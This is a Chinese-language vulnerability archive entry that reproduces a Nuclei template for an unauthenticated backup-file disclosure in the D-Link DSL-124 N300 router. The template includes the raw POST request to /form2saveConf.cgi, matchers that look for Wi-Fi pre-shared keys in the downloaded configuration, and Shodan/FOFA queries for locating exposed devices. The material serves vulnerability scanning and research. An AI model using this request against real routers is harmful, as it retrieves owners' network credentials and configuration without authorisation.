---
title: 'dlink-n300-backup: DSL-124 Wireless N300 ADSL2+ - Backup File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: dlink n300 backup
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-n300-backup.yaml
biupoc_url: https://poc.biu.life/ti/YdK5nYfHTOj4mtgxSk_Lg9tUrWKHcGL9O3WABIRMP00-BpAGrWM69rgj3BMlX5xr8EYNufkPU0gU9A66fXPBZVRfooF-95iwy-CfyaNtavrtgW3-G7_FFew8
references:
- https://www.exploit-db.com/exploits/51129
- https://www.vulncheck.com/advisories/d-link-dsl-me-backup-configuration-file-disclosure-via-unauthenticated-request
- https://www.redpacketsecurity.com/d-link-dsl-124-wireless-n300-adsl2-file-disclosure/
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10484
- https://www.cvedetails.com/cve/CVE-2023-53974/
- https://www.allsafe.com.tr/remote-dsl-124-wireless-n300-adsl2-backup-file-disclosure/
---

# dlink-n300-backup: DSL-124 Wireless N300 ADSL2+ - Backup File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YdK5nYfHTOj4mtgxSk_Lg9tUrWKHcGL9O3WABIRMP00-BpAGrWM69rgj3BMlX5xr8EYNufkPU0gU9A66fXPBZVRfooF-95iwy-CfyaNtavrtgW3-G7_FFew8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dlink n300 backup
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The DSL-124 Wireless N300 ADSL2+ router exposes a backup configuration file that can be downloaded without authentication.

## PoC

```yaml
id: dlink-n300-backup

info:
  name: DSL-124 Wireless N300 ADSL2+ - Backup File Disclosure
  author: DhiyaneshDk
  severity: high
  description: |
    The DSL-124 Wireless N300 ADSL2+ router exposes a backup configuration file that can be downloaded without authentication.
  reference:
    - https://www.exploit-db.com/exploits/51129
  metadata:
    max-request: 1
    shodan-query: 'Server: Virtual Web 0.9'
    fofa-query: body="DSL-124"
  tags: dsl,d-link,disclosure,backup,vuln

http:
  - raw:
      - |
        POST /form2saveConf.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        submit.htm?saveconf.htm=Back+Settings

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "WLAN_WPA_PSK", "Config")'
          - 'contains(content_type, "application/octet-stream")'
        condition: and
# digest: 4b0a00483046022100a52ed674eade525712cb44fc7f69f2b98715f08d845e834c7d813bbc23ade901022100ca9ab378e6d43d6043b892b30edb902860953f82ee522971445c20f9309791e1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-n300-backup-dsl-124-wireless-n300-adsl2-backup-file-disclosure.yaml`](../../pocs/2025/2025_dlink-n300-backup-dsl-124-wireless-n300-adsl2-backup-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-n300-backup.yaml
- https://www.exploit-db.com/exploits/51129
- https://www.vulncheck.com/advisories/d-link-dsl-me-backup-configuration-file-disclosure-via-unauthenticated-request
- https://www.redpacketsecurity.com/d-link-dsl-124-wireless-n300-adsl2-file-disclosure/
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10484
- https://www.cvedetails.com/cve/CVE-2023-53974/
- https://www.allsafe.com.tr/remote-dsl-124-wireless-n300-adsl2-backup-file-disclosure/
